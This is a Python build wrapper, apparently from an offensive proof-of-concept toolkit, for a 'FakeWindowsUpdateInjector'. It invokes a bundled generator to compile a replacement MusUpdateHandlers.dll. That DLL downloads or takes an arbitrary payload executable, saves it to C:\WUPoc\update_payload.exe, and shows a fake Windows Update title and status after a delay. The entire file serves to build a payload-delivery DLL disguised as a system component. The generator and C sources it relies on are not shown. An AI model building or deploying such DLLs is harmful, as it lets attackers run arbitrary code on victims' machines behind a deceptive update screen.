"""Builder bridge for the bundled FakeWindowsUpdateInjector wugen.py."""

from __future__ import annotations

import hashlib
import json
import os
import subprocess
import sys
from pathlib import Path
from typing import Dict, Optional, Tuple

ASSETS_DIR = Path(__file__).resolve().parent.parent / "assets" / "win_update"
WUGEN = ASSETS_DIR / "wugen.py"
PATCHED_MUI = ASSETS_DIR / "MusUpdateHandlers1_patched.dll.mui"

DEFAULT_TITLE = "2099-13 Update to infect your computer (KB6969420)"
DEFAULT_STATUS = "Your PC is being hacked right now"
DEFAULT_DELAY = "6000"
DEFAULT_SAVE_PATH = r"C:\WUPoc\update_payload.exe"


class BuildError(RuntimeError):
    pass


def is_url(value: str) -> bool:
    value = value.strip().lower()
    return value.startswith("http://") or value.startswith("https://")


def build_key(params: Dict[str, str]) -> str:
    payload = params.get("payload", "").strip()
    relevant = {
        "payload": payload,
        "mode": "url" if is_url(payload) else "local",
        "save_path": params.get("save_path", DEFAULT_SAVE_PATH),
        "title": params.get("title", DEFAULT_TITLE),
        "status": params.get("status", DEFAULT_STATUS),
        "delay": params.get("delay", DEFAULT_DELAY),
        "src": hashlib.sha256((ASSETS_DIR / "mu_proxy_main.c").read_bytes()).hexdigest(),
        "wugen": hashlib.sha256(WUGEN.read_bytes()).hexdigest(),
    }
    return hashlib.sha256(json.dumps(relevant, sort_keys=True).encode()).hexdigest()[:16]


def build_dll(
    params: Dict[str, str],
    out_path: str,
    gcc: Optional[str] = None,
    timeout: int = 600,
) -> Tuple[str, str]:
    """Build a customized MusUpdateHandlers.dll at out_path.

    Returns (dll_path, build_output). Raises BuildError on failure.
    """
    if not WUGEN.is_file():
        raise BuildError(f"bundled wugen.py not found at {WUGEN}")
    out = Path(out_path)
    out.parent.mkdir(parents=True, exist_ok=True)

    payload = (params.get("payload") or "").strip()
    if not payload:
        raise BuildError("payload is required (URL or local executable path)")
    cmd = [sys.executable, str(WUGEN)]
    if is_url(payload):
        cmd += ["--url", payload, "--path", params.get("save_path") or DEFAULT_SAVE_PATH]
    else:
        cmd += ["--path", payload]
    cmd += [
        "--title", params.get("title") or DEFAULT_TITLE,
        "--status", params.get("status") or DEFAULT_STATUS,
        "--delay", str(params.get("delay") or DEFAULT_DELAY),
    ]
    if gcc:
        cmd += ["--gcc", gcc]
    cmd += ["-o", str(out)]

    env = dict(os.environ)
    try:
        proc = subprocess.run(
            cmd, capture_output=True, text=True, timeout=timeout, env=env,
            encoding="utf-8", errors="replace",
        )
    except subprocess.TimeoutExpired:
        raise BuildError(f"wugen.py timed out after {timeout}s")
    except OSError as exc:
        raise BuildError(str(exc))
    output = ((proc.stdout or "") + (proc.stderr or "")).strip()
    if proc.returncode != 0 or not out.is_file() or out.stat().st_size == 0:
        tail = "\n".join(output.splitlines()[-8:]) if output else "no build output"
        raise BuildError(f"wugen.py failed (exit {proc.returncode}): {tail}")
    return str(out), output


def cached_build(params: Dict[str, str], cache_dir: str) -> str:
    """Build (or reuse) the DLL in cache_dir keyed by payload/display params."""
    key = build_key(params)
    target = Path(cache_dir) / key / "MusUpdateHandlers.dll"
    if target.is_file() and target.stat().st_size > 0:
        return str(target)
    dll, _ = build_dll(params, str(target))
    return dll
